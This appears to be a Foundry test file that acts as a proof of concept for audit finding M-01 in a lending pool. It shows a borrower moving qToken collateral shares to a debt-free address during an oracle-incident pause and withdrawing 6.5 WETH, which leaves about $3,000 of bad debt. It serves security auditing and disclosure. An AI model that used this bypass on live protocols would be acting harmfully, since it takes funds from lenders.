// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import { Pausable } from "@openzeppelin/contracts/utils/Pausable.sol";

import { qToken } from "quicklend/tokens/qToken.sol";

import { PoolFixture } from "../utils/PoolFixture.sol";

/// @notice M-01 PoC. While the pool is paused, `withdraw` refuses accounts with debt so that a mispriced
///         feed (the usual reason to pause) cannot be used to pull collateral out. A qToken transfer is
///         not paused and is checked against that same mispriced feed, so a borrower moves collateral
///         shares to a debt-free address, which then withdraws them during the pause.
///         These tests PASS while the bug is present.
contract M01_PauseBypassViaQTokenTransferTest is PoolFixture {
    function setUp() public override {
        super.setUp();
        // Bob: 10 WETH ($20,000) collateral, borrows 10,000 USDC. HF (liq. threshold) = 1.6.
        vm.startPrank(bob);
        pool.supply(address(weth), 10e18);
        pool.borrow(address(usdc), 10_000e6);
        vm.stopPrank();

        // Incident: the WETH feed reports 2x the real price; the owner pauses the pool.
        oracle.setPrice(address(weth), 4000e18);
        pool.pause();
    }

    function test_M01_withdrawIsBlockedForBorrowerDuringPause() public {
        vm.prank(bob);
        vm.expectRevert(Pausable.EnforcedPause.selector);
        pool.withdraw(address(weth), 1e18);
    }

    function test_M01_borrowerExtractsCollateralDuringPauseViaTransfer() public {
        // 3.5 WETH at the bad $4,000 price x 0.75 LTV = $10,500 >= $10,000 debt, so the check passes.
        qToken qWeth = _q(address(weth));
        vm.prank(bob);
        qWeth.transfer(bobAlt, 6.5e18);

        uint256 before = weth.balanceOf(bobAlt);
        vm.prank(bobAlt); // no debt, so the pause lets it out
        pool.withdraw(address(weth), type(uint256).max);
        uint256 extracted = weth.balanceOf(bobAlt) - before;
        assertApproxEqAbs(extracted, 6.5e18, 1, "6.5 WETH left the pool during the pause");

        // Feed is fixed and the pool unpaused: Bob is left with 3.5 WETH ($7,000) against $10,000 of debt.
        oracle.setPrice(address(weth), 2000e18);
        pool.unpause();

        assertLt(pool.getUserHealthFactor(bob), 0.6e18, "position is deeply underwater");
        uint256 collateralUsd = pool.balanceOfUnderlying(address(weth), bob) * 2000; // 18 dp -> USD
        uint256 debtUsd = pool.borrowBalance(address(usdc), bob) * 1e12; // 6 dp -> 18 dp
        assertGt(debtUsd, collateralUsd + 2_900e18, "~$3,000 of bad debt created during the pause");
    }
}
